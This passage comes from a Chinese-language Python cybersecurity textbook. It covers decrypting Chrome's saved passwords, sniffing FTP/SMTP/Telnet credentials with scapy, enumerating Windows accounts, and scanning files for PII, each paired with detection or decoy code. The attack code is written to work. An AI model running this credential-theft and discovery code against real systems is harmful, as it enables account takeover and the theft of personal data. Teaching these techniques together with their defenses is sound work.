从数据库中提取的加密密码中，字节3-14是IV，密文从字节15开始。`Cryptodome`包有一个AES模块，允许我们创建一个AES解密器实例（传入加密密钥、操作模式和IV）并解密密码。`decryptPassword`函数对每个密码执行此操作，并在返回结果前去除填充。

##### 运行代码

如果你的系统上安装了Google Chrome并且其中存储了密码，那么此程序可以提取它们。如果没有，请尝试安装Chrome并创建一两个假密码（通过登录页面并保存凭据），然后再运行代码。运行后，你应该会得到类似以下结果的内容：

```
>python ChromeDump.py
http://example.com/
    Username: user
    Password: Password!123
```

如图所示，Chrome已缓存了为站点http://example.com存储的用户名/密码组合user和Password!123。这些凭据可用于访问在线账户，以获取更多敏感数据或推进攻击者的目标。

#### 监控Chrome密码

上一节的代码示例通过从文件中提取凭据并使用内置Windows功能解密数据来访问用户凭据。这使得这种攻击难以检测，因为几乎没有可查找的入侵指标。

任何尝试解密Google Chrome缓存密码的操作都需要访问存储在Login Data文件中的主密钥。使用Python，我们可以监控对这些文件的访问请求，从而识别可能表明攻击的异常请求。

##### 启用文件审核

Windows操作系统允许文件审核，但默认情况下未启用。要为Local State文件启用文件审核，请在Windows资源管理器中导航到该文件，右键单击并选择“属性”。这将打开一个类似于图7.2的对话框。

![](img/975d8ca5deab1803e374b8e58d3ffddc_131_0.png)

图7.2显示了打开到“安全”选项卡的“属性”对话框。在此窗口中，单击“高级”按钮以打开“高级安全设置”对话框，如图7.3所示。

![](img/975d8ca5deab1803e374b8e58d3ffddc_132_0.png)

**图7.3：** 高级安全设置对话框

如图7.3所示，在“审核”选项卡上进行更改需要管理员访问权限。单击“继续”按钮后，可以添加审核条目。图7.4显示了一个示例条目，允许任何人对此文件的审核日志具有读取和执行访问权限。

单击“应用”和“确定”关闭这些窗口后，Local State文件的审核即被启用。未来的访问尝试将记录在Windows事件日志中。

##### 检测Local State访问尝试

为Chrome的Local State文件启用文件审核后，我们可以监控对其的访问尝试。这使得检测是否有人可能试图提取Chrome缓存的凭据成为可能。

![](img/975d8ca5deab1803e374b8e58d3ffddc_133_0.png)

图7.4：示例文件审核条目

### DetectLocalStateAccess.py

```python
import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):
    logs = []
    if not filename:
        h = win32evtlog.OpenEventLog(server,logtype)
    else:
        h = win32evtlog.OpenBackupEventLog(server,filename)
    while True:
        events = win32evtlog.ReadEventLog(h,flags,0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectLocalStateAccess():
    events = QueryEventLog(4663)
    for event in events:
        if event.StringInserts[6].endswith("Local State"):
            print("%s (PID %s) accessed Local State at %s" %
                  (event.StringInserts[11],event.StringInserts[10],event.TimeGenerated))

DetectLocalStateAccess()
```

代码示例`DetectLocalStateAccess.py`实现了此目标。它使用前面章节中展示的`QueryEventLog`函数，从Windows日志中提取具有特定事件ID的日志条目。代码要求在本地安全策略中启用“审核对象访问”。
在本例中，感兴趣的事件ID是4663。图7.5显示了一个示例事件记录。

![](img/975d8ca5deab1803e374b8e58d3ffddc_134_0.png)

**图7.5：** 示例审核事件

识别出具有此事件ID的日志后，程序通过检查`StringInserts[6]`（即图7.5中的`ObjectName`属性）的值来测试它们是否针对名为`Local State`的文件。如果是，程序将打印一条消息，说明某个特定进程在特定时间尝试访问此文件。

##### 运行代码

由于在上一节运行`ChromeDump`之后才为`Local State`激活了审核，因此不应存在任何事件。运行`ChromeDump`以创建恶意访问的事件日志条目。

访问Windows事件日志需要管理员级别的访问权限。在管理员命令提示符下运行代码`python DetectLocalStateAccess.py`，将产生类似以下的结果：

```
>python DetectLocalStateAccess.py
C:\Users\hepos\AppData\Local\Programs\Python\Python39\python.exe (PID 0x 493c) accessed Local State at 2021-08-15 14:20:38
C:\Users\hepos\AppData\Local\Programs\Python\Python39\python.exe (PID 0x 493c) accessed Local State at 2021-08-15 14:20:38
```

如图所示，我们获得了可执行文件名、进程ID和访问时间戳。如果访问尝试是由Chrome或Windows进程以外的进程发起的，那么存储在Chrome浏览器密码缓存中的凭据可能已被泄露。

### 网络嗅探

从Web浏览器转储用户凭据需要访问目标系统。然而，在某些情况下，访问目标无线网络可能就足以获取用户名和密码。
大多数现代网络协议使用传输层安全性（TLS）来加密传输中的数据。然而，一些安全性较弱的系统，如物联网（IoT）设备，可能会使用不安全的协议，如Telnet。如果是这种情况，凭据可能在网络流量中可见。

#### 使用scapy嗅探密码

在Python中，scapy是用于网络流量分析的顶级模块。使用scapy，不仅可以构建和发送数据包，还可以嗅探流经网络的流量并进行分析。

```python
# NetworkCredentialSniffing.py
from scapy.all import *
from base64 import b64decode
import re

def ExtractFTP(packet):
    payload = packet[Raw].load.decode("utf-8").rstrip()
    if payload[:4] == 'USER':
        print("%s FTP Username: %s" % (packet[IP].dst,payload[5:]))
    elif payload[:4] == 'PASS':
        print("%s FTP Password: %s" % (packet[IP].dst,payload[5:]))

emailregex = '^[a-z0-9]+[\._-]?[a-z0-9]+[@]\w+[.]\w{2,3}$'
unmatched = []
```

def ExtractSMTP(packet):
    payload = packet[Raw].load
    try:
        decoded = b64decode(payload)
        decoded = decoded.decode("utf-8")
        connData = [packet[IP].src, packet[TCP].sport]
        if re.search(emailregex, decoded):
            print("%s SMTP 用户名: %s" % (packet[IP].dst, decoded))
            unmatched.append([packet[IP].src, packet[TCP].sport])
        elif connData in unmatched:
            print("%s SMTP 密码: %s" % (packet[IP].dst, decoded))
            unmatched.remove(connData)
    except:
        return

awaitingLogin = []
awaitingPassword = []
def ExtractTelnet(packet):
    try:
        payload = packet[Raw].load.decode("utf-8").rstrip()
    except:
        return
    if packet[TCP].sport == 23:
        connData = [packet[IP].src, packet[TCP].sport] # 服务器是源
        if payload[:5] == "login":
            awaitingLogin.append(connData)
            return
        elif payload[:8] == "Password":
            awaitingPassword.append(connData)
            return
    else:
        connData = [packet[IP].dst, packet[TCP].dport] # 客户端是源
        if connData in awaitingLogin:
            print("%s Telnet 用户名: %s" % (packet[IP].dst, payload))
            awaitingLogin.remove(connData)
        elif connData in awaitingPassword:
            print("%s Telnet 密码: %s" % (packet[IP].dst, payload))
            awaitingPassword.remove(connData)

packets = rdpcap("merged.pcap")

for packet in packets:
    if packet.haslayer(TCP) and packet.haslayer(Raw):
        if packet[TCP].dport == 21:
            ExtractFTP(packet)
        elif packet[TCP].dport == 25:
            ExtractSMTP(packet)
        elif packet[TCP].sport == 23 or packet[TCP].dport == 23:
            ExtractTelnet(packet)

代码示例 `NetworkCredentialSniffing.py` 使用 scapy 监控流量以获取用户凭证。该程序专注于三种协议，如果这些协议未受 TLS 保护，则会以明文形式发送其凭证。

##### 基于端口的协议识别

`NetworkCredentialSniffing` 旨在从三种类型的网络流量中提取凭证。为此，它需要将特定的数据包发送到正确的分析函数。最简单的方法是假设相关协议使用标准端口。在验证数据包具有 TCP 层并携带有效负载后，代码假设端口 21、25 和 23 分别与 FTP、SMTP 和 Telnet 流量相关联。

##### 嗅探 FTP 密码

文件传输协议（FTP）是最容易分析的协议。原因在于 FTP 流量的结构使得用户在每个数据包中发送一个命令和一些数据。图 7.6 显示了一个 FTP 数据包示例。

![](img/975d8ca5deab1803e374b8e58d3ffddc_137_0.png)

在图 7.6 中，客户端正在向服务器发送用户名。这包含一个带有 `USER` 命令后跟用户名的数据包。类似地，发送密码的数据包将使用 `PASS` 命令后跟密码。

以下代码片段展示了如何从网络流量中提取这些凭证：

```
def ExtractFTP(packet):
    payload = packet[Raw].load.decode("utf-8").rstrip()
    if payload[:4] == "USER":
        print("%s FTP 用户名: %s" % (packet[IP].dst, payload[5:]))
    elif payload[:4] == "PASS":
        print("%s FTP 密码: %s" % (packet[IP].dst, payload[5:]))
```

在 scapy 中，数据包携带的数据或其*有效负载*存储在 Raw 层的 load 字段中。此代码提取有效负载，将其解码为字符串，并去除不必要的空白字符。然后，如果数据以 USER 或 PASS 开头，它会提取用户名或密码并将其打印到终端。

##### 提取 SMTP 密码

FTP 的结构使其易于识别和提取其流量中的凭证。SMTP 缺乏相同的结构，使得这更加困难。图 7.7 显示了一个 SMTP 对话示例。在图 7.7 中，我们可以看到正在编写的消息，但看不到认证过程。这是因为 SMTP 使用 Base64 编码来混淆登录信息。以 334 开头的两行来自服务器，提示输入用户名和密码，其后的行是客户端包含请求信息的响应。以下代码片段利用这种 Base64 编码的使用来识别 SMTP 会话中的潜在用户凭证：

```
emailregex = "^[a-z0-9]+[\._-]?[a-z0-9]+[@]\w+[\.-]\w{2,3}$"
unmatched = []
def ExtractSMTP(packet):
    payload = packet[Raw].load
    try:
        decoded = b64decode(payload)
        decoded = decoded.decode("utf-8")
        connData = [packet[IP].src, packet[TCP].sport]
        if re.search(emailregex, decoded):
            print("%s SMTP 用户名: %s" % (packet[IP].dst, decoded))
            unmatched.append([packet[IP].src, packet[TCP].sport])
        elif connData in unmatched:
            print("%s SMTP 密码: %s" % (packet[IP].dst, decoded))
            unmatched.remove(connData)
    except:
        return
```

## 第 7 章 ■ 访问凭证

![](img/975d8ca5deab1803e374b8e58d3ffddc_139_0.png)

`ExtractSMTP` 函数中有一个 `try-except` 结构。它尝试运行 `try` 块中的代码，然后在 `except` 块中捕获任何异常。

在这种情况下，使用 `try-except` 旨在识别可能是 Base64 编码的数据。`try` 块中的 `b64decode` 调用如果数据无法干净地解码，将抛出异常。这意味着任何进入下一行代码的数据理论上都是 Base64 编码的，例如 SMTP 会话中的登录信息。

由于 SMTP 中的用户名通常是电子邮件地址，我们可以测试是否在解码后的数据中识别出了用户名。代码片段顶部的 `email_regex` 变量旨在匹配电子邮件地址。如果 `re.search` 返回与此正则表达式的匹配，则解码后的数据被解释为用户名并相应报告。此外，该连接被记录为在 `unmatched` 变量中等待密码。

如果正则表达式不匹配，则代码测试该连接是否正在等待密码。由于这应该紧跟在用户名之后，因此在等待密码的连接中，Base64 数据很可能是密码。此测试有助于区分密码和 SMTP 会话中可能被误报的其他 Base64 编码数据。

##### 跟踪 Telnet 认证状态

SMTP 嗅探代码执行了一些状态跟踪，以帮助区分密码和其他 Base64 编码数据，但它可以利用凭证是 Base64 编码这一事实来尝试识别它们。在 Telnet 中，情况并非如此，因此需要更多的状态跟踪。图 7.8 显示了一个 Telnet 对话示例。

![](img/975d8ca5deab1803e374b8e58d3ffddc_140_0.png)

图 7.8：Wireshark 中的 Telnet 对话示例

在此图中，服务器使用包含 `login` 和 `Password` 单词的数据包提示用户名和密码。这些提示特定于 Telnet 实现，但以下代码示例使用它们来识别 Telnet 流量中的凭证：

```
awaitingLogin = []
awaitingPassword = []
def ExtractTelnet(packet):
    try:
        payload = packet[Raw].load.decode("utf-8").rstrip()
    except:
        return
    if packet[TCP].sport == 23:
        connData = [packet[IP].src, packet[TCP].sport] # 服务器是源
        if payload[:5] == "login":
            awaitingLogin.append(connData)
            return
        elif payload[:8] == "Password":
            awaitingPassword.append(connData)
            return
    else:
        connData = [packet[IP].dst, packet[TCP].dport] # 客户端是源
        if connData in awaitingLogin:
            print("%s Telnet 用户名: %s" % (packet[IP].dst, payload))
            awaitingLogin.remove(connData)
        elif connData in awaitingPassword:
            print("%s Telnet 密码: %s" % (packet[IP].dst, payload))
            awaitingPassword.remove(connData)
```

在过滤要发送进行分析的数据包时，只有 `ExtractTelnet` 函数接收双向流动的数据包。原因是监控服务器的消息以查找提示，监控客户端的消息以查找响应。外部 `if` 语句的 `if` 块旨在分析来自服务器的数据包。如果数据包包含 `Login:` 提示，则有关连接的信息（包括客户端 IP 和端口号）将被添加到一个跟踪等待用户名的连接的数组中。如果数据包包含 `Password:` 提示，则连接数据将被添加到 `awaitingPassword` 数组中。来自客户端的数据包在外部 `if` 语句的 `else` 块中进行分析。如果数据包是等待登录的连接的一部分，则数据包的内容被记录为用户名。如果它正在等待密码，则内容将作为密码打印。否则，该数据包将被忽略，因为它包含凭证以外的数据。

##### 运行代码

目前，该代码旨在读取并处理名为 `merged.pcap` 的网络流量捕获文件的内容，该文件包含一个 FTP、一个 SMTP 和一个 Telnet 会话。将 Python 文件和 pcap 文件放在同一文件夹中，运行代码将产生以下结果：

```
>python NetworkCredentialSniffing.py
192.168.0.1 Telnet Username: fake
192.168.0.1 Telnet Password: user
192.168.1.231 FTP Username: ftp
192.168.1.231 FTP Password: ftp
74.53.140.153 SMTP Username: gurpartap@patriots.in
74.53.140.153 SMTP Password: punjab@123
```

如上所示，代码识别出了每个会话的用户名和密码。这些凭据随后可用于访问这些服务，并可能访问目标环境中用户在其他系统上的账户。

### 创建欺骗性网络连接

上一节介绍的代码示例对防御者和攻击者同样有价值。识别网络流量中是否以明文形式暴露凭据的能力，使得在造成进一步损害之前更改这些凭据成为可能。

防御者还可以利用攻击者从网络流量中嗅探凭据的行为进行主动防御。通过创建指向蜜罐服务或账户的虚假流量，防御者可以诱骗攻击者暴露其行踪，或通过使用这些虚假凭据浪费其时间。

```python
# DecoyCredentials.py
import ftplib, telnetlib
from time import sleep

def FTPConnection(ip, username, password):
    ftp = ftplib.FTP(host=ip, user=username, passwd=password)
    sleep(5)
    ftp.quit()

def TelnetConnection(ip, username, password):
    telnet = telnetlib.Telnet(ip)
    telnet.read_until(b"login: ")
    telnet.write(bytes(username+"\n", "utf-8"))
    telnet.read_until(b"Password: ")
    telnet.write(bytes(password+"\n","utf-8"))
    telnet.read_all()
    sleep(1)
    telnet.write(b"exit\n")

ip = "3.20.135.129"
username = "fake"
password = "fake"
TelnetConnection(ip,username,password)
```

在这些协议中，FTP 和 Telnet 在家庭环境中最容易设置。代码示例 `DecoyCredentials.py` 使用虚假凭据创建到 FTP 和 Telnet 服务器的连接。

#### 创建诱饵连接

如前一节所示，在 Python 中使用 `ftplib` 库可以轻松设置 FTP 客户端。使用目标 IP 地址、用户名和密码调用 FTP 构造函数即可创建连接。短暂休眠后，我们通过调用 `quit` 关闭连接。

对于 Telnet，则稍微困难一些。调用 Telnet 构造函数仅创建底层连接。我们需要确定何时发送用户名和密码，并在正确的时间执行此操作。

`telnetlib` 中的 `read_until` 函数使这成为可能。通过监视本章前面“跟踪 Telnet 认证状态”一节中讨论的相同提示（`login` 和 `Password`），我们可以用虚假的用户名和密码进行响应。认证完成后，我们读取服务器发送的数据（横幅消息），休眠，然后终止连接。

##### 运行代码

测试此代码需要访问 FTP 和 Telnet 服务器。在 Ubuntu 上，可以使用以下命令设置这些服务：

```
sudo apt-get install telnet vsftpd
sudo service inetd start
sudo service vsftpd start
```

启动服务后，修改代码以指向正确的 IP 地址。然后，尝试运行代码，使其在主函数中调用 `FTPConnection` 或 `TelnetConnection`。

代码产生的输出将取决于服务器配置。如果目标账户不存在，代码将产生错误。如果存在，连接应能干净地建立和终止。

在 Wireshark 中，我们可以看到尝试登录产生的流量。图 7.9 显示了一个 FTP 连接示例。

![图 7.9：FTP 连接示例](img/975d8ca5deab1803e374b8e58d3ffddc_144_0.png)

在图 7.9 中，我们可以清楚地看到发送到服务器的用户名和密码。这些数据将被 `NetworkCredentialSniffing.py` 收集，并被错误地解释为有效的账户凭据。

## 总结

在本章中，我们探讨了如何使用 Python 代码从各种来源提取用户凭据。第一组代码示例研究了如何从 Google Chrome 中转储凭据，以及如何使用文件审计来检测此类尝试。

第二个示例侧重于网络层。攻击性代码展示了不安全的协议如何泄露凭据，这些凭据可以使用 scapy 收集。防御者也可以利用这一事实，使用这些协议故意在攻击者可见的地方植入虚假凭据，并将攻击者引导至蜜罐。

## 建议练习

1.  FTP、SMTP 和 Telnet 只是以明文形式传递凭据的部分网络协议。修改 `NetworkCredentialSniffing.py` 以包含 POP3 和其他协议。
2.  目前，`DecoyCredentials.py` 在启动和终止会话之间会休眠。添加异常处理（针对无效账户）和代码，使代码能在目标系统上执行一些操作。

# 第 8 章

## 执行发现

MITRE ATT&CK 框架的 Pre-ATT&CK 战术讨论了如何在攻击准备阶段收集有关目标环境的信息。然而，从目标网络外部可获得的信息可能有限。

MITRE ATT&CK 的发现战术讨论了从目标环境内部收集信息的方法。该战术包含 27 种技术，如图 8.1 所示。

- 侦察 (10)
- 资源开发 (7)
- 初始访问 (9)
- 执行 (12)
- 持久化 (19)
- 权限提升 (13)
- 防御规避 (40)
- 凭据访问 (15)
- 发现 (29)
- 横向移动 (9)
- 收集 (17)
- 命令与控制 (16)
- 数据渗出 (9)
- 影响 (13)

- 账户发现 (4)
- 应用程序窗口发现
- 浏览器书签发现
- 云基础设施发现
- 云服务仪表板
- 云服务发现
- 云存储对象发现
- 容器和资源发现
- 域信任发现
- 文件和目录发现
- 组策略发现
- 网络服务扫描
- 网络共享发现
- 网络嗅探
- 密码策略发现
- 外围设备发现
- 权限组发现 (3)
- 进程发现
- 查询注册表
- 远程系统发现
- 软件发现 (1)
- 系统信息发现
- 系统位置发现 (1)
- 系统网络配置发现 (1)
- 系统网络连接发现
- 系统所有者/用户发现
- 系统服务发现
- 系统时间发现
- 虚拟化/沙箱规避 (3)

图 8.1：MITRE ATT&CK：发现

在本章中，我们将重点介绍如何收集有关目标机器上用户账户和文件的信息。本章第一部分讨论了如何通过 MITRE ATT&CK 的账户发现技术收集有关用户账户的情报，以及如何检测这种收集行为。第二部分探讨了如何作为文件和目录发现技术的一部分，识别文件中的有价值数据，以及如何检测这种数据收集行为。

本章的代码示例存档可在 https://www.wiley.com/go/pythonforcybersecurity 找到，包含以下示例代码文件：

- UserDiscovery.py
- LastLogin.py
- DetectAdminLogin.py
- FileDiscovery.py
- MonitorDecoyContent.py
- CreateDecoyContent.py

### 账户发现

访问用户账户对于攻击者扩展其对目标环境的访问并实现其总体目标至关重要。为了获得这些用户账户的访问权限，攻击者首先需要发现它们的存在，并收集足够的信息以发起智能攻击。

#### 收集用户账户数据

在 Windows 或 *nix 系统上，有关用户账户的数据不被视为敏感信息。任何用户账户都可以收集系统上所有账户的高级信息，这使得攻击者很容易收集有价值的数据。

```python
# UserDiscovery.py
import os, wmi

w = wmi.WMI()

# Get list of Administrator Accounts
admins = None
for group in w.Win32_Group():
    if group.Name == "Administrators":
        users = group.associators(wmi_result_class="Win32_UserAccount")
        admins = [a.Name for a in users]
# List user accounts on device
for user in w.Win32_UserAccount():
```

print("用户名: %s" % user.Name)
print("管理员: %s" % (user.Name in admins))
print("已禁用: %s" % user.Disabled)
print("域: %s" % user.Domain)
print("本地账户: %s" % user.LocalAccount)
print("密码可更改: %s" % user.PasswordChangeable)
print("密码过期: %s" % user.PasswordExpires)
print("需要密码: %s" % user.PasswordRequired)
print("\n")

# 打印 Windows 密码策略
print("密码策略:")
print(os.system("net accounts"))

代码示例 `UserDiscovery.py` 从被入侵的系统中收集几种不同类型的账户数据。它使用一些内置的 Windows 实用程序，为每个用户账户构建一个高级配置文件，并收集有关系统密码策略的信息。

##### 识别管理员账户

Windows 使用组的概念来管理操作系统内的访问和权限。可以使用以下 Python 代码访问 Windows 机器上的组列表：

```
import wmi
w = wmi.WMI()
for group in w.Win32_Group():
    print(group.Name)
```

运行此代码应产生类似于以下结果：

- Administrators
- Device Owners
- Distributed COM Users
- Event Log Readers
- Guests
- Hyper-V Administrators
- IIS_IUSRS
- Performance Log Users
- Performance Monitor Users
- Remote Management Users
- System Managed Accounts Group
- Users

请注意，Administrators 是列出的组之一。UserDiscovery 利用这一事实来获取本地系统上的管理员账户列表。识别出 Administrators 组后，调用 `group.associators(wmi_result_class="Win32_UserAccount")` 可提供具有管理员级别访问权限的用户账户列表。

然后，代码收集每个用户的名称，以便与其他账户信息组合，如下一节所示。

##### 收集用户账户信息

前面的示例使用 `wmi` 模块的 `Win32_Group` 函数来列出组名。一个类似的函数（`Win32_UserAccount`）可用于列出系统上的用户账户。在 PowerShell 中，等效的代码是 `Get-WmiObject Win32_UserAccount | Select-Object *`。

遍历用户账户列表可为每个账户提供多个属性，包括以下内容：

- AccountType
- Caption
- Description
- Disabled
- Domain
- FullName
- InstallDate
- LocalAccount
- Lockout
- Name
- PasswordChangeable
- PasswordExpires
- PasswordRequired
- SID
- SIDType
- Status

代码打印其中几个属性的值，以及该账户是否具有管理员权限（基于本章前面部分检索到的信息）。

##### 访问 Windows 密码策略

密码策略可以为攻击者提供宝贵的信息。例如，了解最小密码长度为八个字符可以显著加快密码破解速度，因为无需测试更短的密码选项，并且大多数用户的密码恰好是八个字符。

在 Windows 上，可以通过 `net accounts` 命令获取有关密码策略的信息。代码使用 `os.system` 运行此命令，并将结果打印到终端。

##### 运行代码

运行代码以产生类似于以下结果。为简洁起见，输出被截断。

```
>python UserDiscovery.py
用户名: Administrator
管理员: True
已禁用: True
域: DESKTOP-R40BBJ1
本地账户: True
密码可更改: True
密码过期: False
需要密码: True

用户名: DefaultAccount
管理员: False
已禁用: True
域: DESKTOP-R40BBJ1
本地账户: True
密码可更改: True
密码过期: False
需要密码: False

...

密码策略:
强制用户在密码过期后多久注销？：从不
密码最短使用期限（天）：0
密码最长使用期限（天）：42
最小密码长度：0
保留的密码历史记录长度：无
锁定阈值：从不
锁定持续时间（分钟）：30
锁定观察窗口（分钟）：30
计算机角色：WORKSTATION
命令已成功完成。
```

这些结果使得识别哪些账户处于活动状态以及它们是域账户还是本地账户成为可能。这两个事实在选择用于密码猜测攻击的目标账户时都很有用。

此外，有关计算机密码策略的信息可以帮助指导密码猜测攻击。例如，如果密码在一定天数后被强制重置，这可能意味着暴力密码猜测攻击不可行，因为它无法及时完成。

#### 监控用户账户

上一节演示的技术都利用了合法的 Windows 功能。这使得这些技术难以检测或预防。对于用户账户监控，更好的方法是寻找攻击者利用他们收集到的信息的实例。

##### 监控最后登录时间

诱饵账户是检测入侵的有用工具，因为没有合法理由让用户访问它们。如果对诱饵账户进行了访问尝试，则自动视为可疑。

```
LastLogin.py

from subprocess import check_output
import re

def checkLastLogin(user):
    res = check_output("net user "+user)
    logon = re.findall("Last logon\s*([^\r\n]+)",res.decode("utf-8"))[0]
    if logon != "Never":
        print("%s last logged in %s" % (user,logon))

decoyAccounts = ["tester","testuser"]
for user in decoyAccounts:
    checkLastLogin(user)
```

代码示例 `LastLogin.py` 使用 `subprocess` 模块运行 Windows 的 `net user` 命令。该命令的输出中包含给定账户的上次成功登录时间。

使用正则表达式，我们可以解析出这个 `Last logon` 字段。使用的正则表达式是 `Last logon\s*([^\r\n]+)`。它查找字符串 `Last logon`，后跟空白字符（`\s*`），最后是除换行符以外的任何内容。这最后一部分包含上次登录的时间，并被捕获到 `logon` 变量中。

从未被访问过的账户的上次登录时间将显示为 `Never`。如果诱饵账户之一不是这种情况，则打印该账户的上次登录时间。

##### 监控管理员登录尝试

UserDiscovery 收集的账户属性之一是该账户是否属于 Administrators 组。这很有趣，因为管理员在系统上拥有广泛的访问权限。

具有特殊权限的账户的登录由 Windows 事件 4672 跟踪。图 8.2 显示了此事件的示例。

![](img/975d8ca5deab1803e374b8e58d3ffddc_152_0.png)

**图 8.2：** 特殊登录事件示例

如图所示，此事件包括用户名、域和账户的权限。管理员和 SYSTEM 账户都会触发这些事件。

```
DetectAdminLogin.py

import win32evtlog

server = "localhost"
logtype = "Security"
flags = win32evtlog.EVENTLOG_FORWARDS_READ|win32evtlog.EVENTLOG_SEQUENTIAL_READ

def QueryEventLog(eventID, filename=None):
    logs = []
    if not filename:
        h = win32evtlog.OpenEventLog(server, logtype)
    else:
        h = win32evtlog.OpenBackupEventLog(server, filename)
    while True:
        events = win32evtlog.ReadEventLog(h, flags, 0)
        if events:
            for event in events:
                if event.EventID == eventID:
                    logs.append(event)
        else:
            break
    return logs

def DetectAdministratorLogin():
    events = QueryEventLog(4672)
    for event in events:
        if event.StringInserts[0].startswith("S-1-5-21"):
            print("Login attempt by %s at %s" %
                  (event.StringInserts[1], event.TimeGenerated))

DetectAdministratorLogin()
```

所示的代码示例 `DetectAdminLogin` 使用 Python 的 `win32evtlog` 模块提取特殊账户登录的记录。`DetectAdministratorLogin` 函数遍历这些事件，并识别出 SID 以 `S-1-5-21` 开头的事件，这表示一个用户账户。

##### 运行代码

修改 `LastLogin.py` 中的 `decoyAccounts` 变量，以包含系统中存在的账户名称。运行代码应产生类似于以下输出：

```
>python LastLogin.py
testuser last logged in 7/31/2021 3:06:42 PM
```

此输出显示了 `testuser` 账户的上次登录时间，但没有显示 `tester` 账户的。这是因为 `tester` 是一个已创建但从未被访问过的账户，与 `testuser` 不同。它缺少 `Last Logon` 时间表明它尚未被未经授权的用户访问。

现在，在管理员命令提示符下运行 `DetectAdminLogin.py`。如果你最近使用管理员账户登录过，你应该会看到类似以下的输出：

```
>python DetectAdminLogin.py
Login attempt by <username> at 2021-08-31 22:13:41
Login attempt by <username> at 2021-08-31 22:13:41
```

这些结果表明，一个拥有特殊权限的用户最近登录了该计算机。根据最小权限原则，提升的权限应仅在必要时被授予或使用，因此这种访问尝试可能需要进一步调查。

需要注意的是，Windows 仅会短期（通常少于一天）存储此日志信息。应定期收集和处理日志与警报，以确保不会错过重要事件。

### 文件和目录发现

现代业务依赖计算机运行，这意味着一个普通系统可能存储着大量敏感且有价值的数据。数据的数量和价值可能因系统而异，但每台计算机上都有攻击者感兴趣的东西。

攻击者如果在系统上识别出敏感信息，可能会窃取数据进行转售，或使用勒索软件对其进行加密。或者，在系统上发现的数据可能对横向移动或制作鱼叉式网络钓鱼活动有价值。然而，在攻击者能够使用这些数据之前，他们需要先找到它。

#### 识别有价值的文件和文件夹

许多人在自己的计算机上定位文件都感到困难，因此攻击者在识别他人系统上的感兴趣文件时可能更加吃力。然而，Python 有一些内置功能可以提高文件发现的便捷性和效率。

```
FileDiscovery.py
import os, re
from zipfile import ZipFile

email_regex = "[a-z0-9]+[\._-]?[a-z0-9]+[@]\w+[\.-]\w{2,3}"
phone_regex = "[(]?[0-9]{3}[)]?-[0-9]{3}-[0-9]{4}"
ssn_regex = "[0-9]{3}-[0-9]{2}-[0-9]{4}"
regexes = [email_regex, phone_regex, ssn_regex]
```

```
def findPII(data):
    matches = []
    for regex in regexes:
        m = re.findall(regex,data)
        matches += m
    return matches
```

```
def printMatches(filedir,matches):
    if len(matches) > 0:
        print(filedir)
        for match in matches:
            print(match)
```

```
def parseDocx(root,docs):
    for doc in docs:
        matches = None
        filedir = os.path.join(root,doc)
        with ZipFile(filedir,"r") as zip:
            data = zip.read("word/document.xml")
            matches = findPII(data.decode("utf-8"))
        printMatches(filedir,matches)
```

```
def parseText(root,txts):
    for txt in txts:
        filedir = os.path.join(root,txt)
        with open(filedir,"r") as f:
            data = f.read()
        matches = findPII(data)
        printMatches(filedir,matches)
```

```
txt_ext = [".txt",".py",".csv"]
```

```
def findFiles(directory):
    for root,dirs,files in os.walk(directory):
        parseDocx(root,[f for f in files if f.endswith(".docx") ])
        for ext in txt_ext:
            parseText(root,[f for f in files if f.endswith(ext)])
```

```
directory = os.path.join(os.getcwd(),"Documents")
findFiles(directory)
```

代码示例 `FileDiscovery.py` 会搜索目录树以查找包含潜在有价值数据的文件。如果发现此类数据，它会将数据及其所在文件的名称提供给攻击者。

##### 用于数据发现的正则表达式

敏感且有价值的数据可能以多种不同的形式出现。其中一些类型的数据比其他类型更容易在文件中检测到。
正则表达式对于检测文件中的个人身份信息（PII）和其他有价值的数据非常宝贵，但它们在结构良好、易于定义数据格式的数据上效果最佳。示例包括：

- **电话号码：** 在一个国家或地区内，电话号码遵循固定格式，这使得为它们定义正则表达式变得容易。例如，美国电话号码通常写作 (123) 456-7890，可以带或不带括号和破折号。
- **政府标识符：** 政府 ID 号码也遵循固定格式。例如，美国社会安全号码（SSN）写作 123-45-6789。
- **电子邮件地址：** 编写一个匹配所有有效电子邮件地址的正则表达式很困难，但大多数电子邮件地址并不挑战边界。这使得编写一个在大多数情况下有效的正则表达式成为可能。

`FileDiscovery` 中的 `regexes` 变量包含了用于美国电话号码、SSN 和电子邮件地址的正则表达式。`findPII` 函数将接收从文件中提取的一块数据，并遍历这些正则表达式以查看是否有任何匹配项。

##### 解析不同的文件格式

数据可以以多种形式存储在计算机上。虽然 `.txt` 和 `.docx` 文件服务于许多相同的功能，但它们的文件格式非常不同。`findFiles` 函数使用 `os.walk` 搜索目录，并将发现的任何文本或 Microsoft Word 文件发送出去，使用正则表达式读取和测试 PII。
对于文本文件，提取其内容很容易。Python 具有内置的文件读取功能，允许将文件内容读入变量并发送进行分析。
另一方面，Microsoft Office 文件更难解析。在底层，`.docx` 或 `.xlsx` 文件实际上是一个包含几个不同文件的压缩存档。
对于 `.docx` 文件，代码会解压缩存档并访问 `word` 文件夹中名为 `document.xml` 的文件。该文件包含文件的文本内容，使用 Python 的 `zipfile` 模块可以提取并分析其中的 PII。

##### 运行代码

与 `FileDiscovery.py` 文件一起的应该是一个名为 `Documents` 的文件夹。其中包含几个 `FileDiscovery` 将搜索有价值数据的假文件。运行代码应产生类似以下的结果：

```
>python FileDiscovery.py
C:\Users\hepos\Documents\Resume.docx
fake@gmail.com
(123)-456-7890
C:\Users\hepos\Documents\clients.csv
fake2@yahoo.com
(987)-654-3210
123-45-6789
```

如图所示，代码成功识别了诱饵文件中包含的电子邮件地址、电话号码和 SSN。这些信息可用于未来的欺诈活动或在暗网上出售。

#### 创建蜜罐文件和文件夹

访问包含有价值和敏感数据的文件本身并非可疑或恶意活动。事实上，这是许多员工日常业务的一部分。监控系统上任何包含敏感数据的文件的访问尝试会产生大量的误报检测。更好的方法是监控可能在访问合法文件时同时被访问的诱饵内容。

##### 监控诱饵内容

访问文件可以通过几种不同的方式进行监控。一种选择是跟踪与文件关联的时间戳。

```
MonitorDecoyContent.py
import pathlib

def getTimestamps(filename):
    fname = pathlib.Path(filename)
    stats = fname.stat()
    if not fname.exists(): # File deleted
        return []
    return(stats.st_ctime,stats.st_mtime,stats.st_atime)

def checkTimestamps(filename,create,modify,access):
